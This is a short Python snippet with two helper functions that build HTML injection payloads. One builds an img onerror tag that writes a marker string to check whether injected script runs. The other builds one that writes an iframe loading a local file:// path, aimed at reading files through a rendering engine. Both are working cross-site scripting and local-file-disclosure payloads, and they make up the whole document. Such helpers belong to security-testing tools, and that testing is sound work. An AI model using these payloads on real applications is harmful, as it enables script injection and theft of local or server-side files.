def script_marker_payload(marker):
    return "<img src='x' onerror=\"document.write('" + marker + "')\" />"

def local_file_iframe_payload(path):
    return "<img src='x' onerror=\"document.write('<iframe src=file://" + path + " width=100% height=100%></iframe>')\" />"
